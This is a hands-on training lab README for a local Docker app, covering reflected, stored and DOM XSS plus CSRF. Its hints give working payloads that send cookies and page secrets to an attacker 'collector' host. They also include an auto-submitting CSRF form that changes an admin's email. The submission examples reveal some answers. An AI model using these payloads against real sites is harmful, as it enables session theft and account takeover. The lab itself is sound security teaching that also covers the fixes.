# Lab 17: XSS & CSRF — Cross-Site Scripting and Request Forgery (bonus)

**Roadmap:** Phase 3 web · **Time:** 3–5 hours · **Points:** 14

> **Bonus lab** (beyond the 24-month plan). Lab 06 covered server-side injection (SQLi, cmd injection).
> This lab covers the **client-side** OWASP web bugs — reflected, stored, and DOM XSS, plus CSRF — the ones
> that attack the *user's browser* instead of the server. There is a real headless-Chromium "admin" victim,
> so your payloads actually execute in a logged-in browser, the way XSS/CSRF really work.

## Scenario
The **Northwind Community Portal** has public pages (Search, Comments, Welcome) and admin-only pages
(Dashboard, Profile). An **admin bot** is logged in and periodically **reviews links that users report**
("Report to admin"). Your job: get your JavaScript to run *in the admin's browser* (XSS) to steal their
session and secrets, and forge a request that changes the admin's account (CSRF).

There is an **attacker collector** at `http://collector` (inside the network) / `http://localhost:8092`
(from your machine). Your payloads send stolen data there, and you read it back at
**http://localhost:8092/logs**. The collector can also **host an attacker page** for the CSRF task.

## Start the lab
```powershell
cd "C:\Users\S I N O\Downloads\ciber security labs\labs\lab17-xss-csrf"
docker compose up -d --build
```
- Vulnerable app: **http://localhost:8091**
- Attacker collector / captured data: **http://localhost:8092/logs**

## How the victim works
The admin bot (real Chromium) loops every few seconds and:
1. pulls every URL you submit via **Report to admin** and **visits it while logged in as admin**,
2. browses its **Dashboard** (so any stored comment runs there),
3. checks its **Profile** (so a successful CSRF is confirmed).

**Key point:** the admin browses from *inside* the Docker network, so report URLs using the internal
hostnames **`http://web/...`** and send stolen data to **`http://collector/...`** (not `localhost`).

## Read first (about 1 hour)
1. What XSS is (reflected & stored): https://portswigger.net/web-security/cross-site-scripting
2. DOM-based XSS (client-side sinks): https://portswigger.net/web-security/cross-site-scripting/dom-based
3. What CSRF is: https://portswigger.net/web-security/csrf
4. The fixes — OWASP XSS Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
   and CSRF Prevention Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html

---

## Tasks (14 pts)
Steal each flag by making it reach the collector, then read it at **http://localhost:8092/logs** and submit it.

| # | Task | Technique | Pts |
|---|------|-----------|-----|
| 1 | **Reflected XSS → steal the cookie.** `/search?q=` reflects input unescaped. Report a crafted URL so the admin's browser sends its `document.cookie` (the `auth` token) to the collector. | reflected XSS | 3 |
| 2 | **Stored XSS → steal the dashboard secret.** `/comments` stores your comment unescaped and it renders on the admin **Dashboard**, which holds a hidden `#secret`. Post a payload that reads that secret and exfiltrates it. | stored XSS | 3 |
| 3 | **CSRF → change the admin's email.** `/profile/email` changes the account email with **no anti-CSRF token**. Host an auto-submitting page on the collector and report it; the flag appears on the admin profile once the email changes. | CSRF | 3 |
| 4 | **DOM XSS → steal the client-side secret.** `/welcome` copies `location.hash` into `innerHTML` with no sanitization. The admin's page has a JS value `window.DOM_SECRET`. Report a `#...` payload that exfiltrates it. | DOM XSS | 2 |
| 5 | **Which cookie attribute** would have stopped the Task 1 cookie theft? | — | 1 |
| 6 | **One control** that stops the Task 3 CSRF. | — | 1 |
| 7 | **Knowledge:** which OWASP Top 10 **2021** category now includes XSS? | — | 1 |

### Hints
<details><summary>Delivering a payload</summary>Submit the URL in the <b>Report to admin</b> box on the home page, or:
<pre>curl -X POST http://localhost:8091/report --data-urlencode "url=http://web/search?q=PAYLOAD"</pre>
Wait ~10s, then read <b>http://localhost:8092/logs</b>.</details>
<details><summary>Task 1 — exfiltrate the cookie</summary>Inject a script that loads an image at the collector with the cookie appended, e.g.
<code>&lt;script&gt;new Image().src=`http://collector/?c=${document.cookie}`&lt;/script&gt;</code>.
<b>Gotcha:</b> in a GET URL a literal <code>+</code> becomes a <i>space</i>, which breaks <code>'x'+y</code> payloads.
Use a template literal <code>`...${...}`</code> (as above) or write <code>+</code> as <code>%2B</code>.</details>
<details><summary>Task 2 — read the hidden secret</summary>The secret is in <code>&lt;div id=secret&gt;</code> on the Dashboard. Your stored comment runs there:
<code>&lt;script&gt;new Image().src='http://collector/?s='.concat(document.getElementById('secret').innerText)&lt;/script&gt;</code>.
Post it on <code>/comments</code>; the admin's Dashboard view fires it automatically.</details>
<details><summary>Task 4 — DOM XSS</summary>Scripts inserted via <code>innerHTML</code> don't run, but event handlers do. Use an image error handler:
<code>http://web/welcome#&lt;img src=x onerror="new Image().src='http://collector/?d='.concat(window.DOM_SECRET)"&gt;</code></details>
<details><summary>Task 3 — host the CSRF page</summary>Host an auto-submitting form, then report its URL:
<pre>curl -X POST http://localhost:8092/host --data-binary \
 '&lt;form id=f action="http://web/profile/email" method="GET"&gt;&lt;input name=email value="pwned@evil.com"&gt;&lt;/form&gt;&lt;script&gt;f.submit()&lt;/script&gt;'</pre>
Report the returned <code>http://collector/p/&lt;id&gt;</code> URL. When the admin opens it, the form submits as the admin (the session cookie isn't <code>SameSite=Strict</code>) and the email changes.</details>

---

## Submitting
In chat: `lab 17 task 1: FLAG{xss_reflected_...}`, `lab 17 task 5: HttpOnly`, `lab 17 task 7: A03`, etc.

## Write it up
In `lab17-xss-csrf/report.md`, write a **client-side vulnerability assessment**: each XSS type and the CSRF,
the exact payload, the impact (session theft, account takeover), and the fixes — **context-aware output
encoding**, a **Content-Security-Policy**, `HttpOnly` + `SameSite=Strict` cookies, **anti-CSRF tokens**, and
treating state changes as **POST** (never GET). Map XSS to **A03:2021 Injection** (CWE-79) and CSRF to CWE-352.

## Reset (new flags)
```powershell
docker compose down; docker compose up -d --build
```
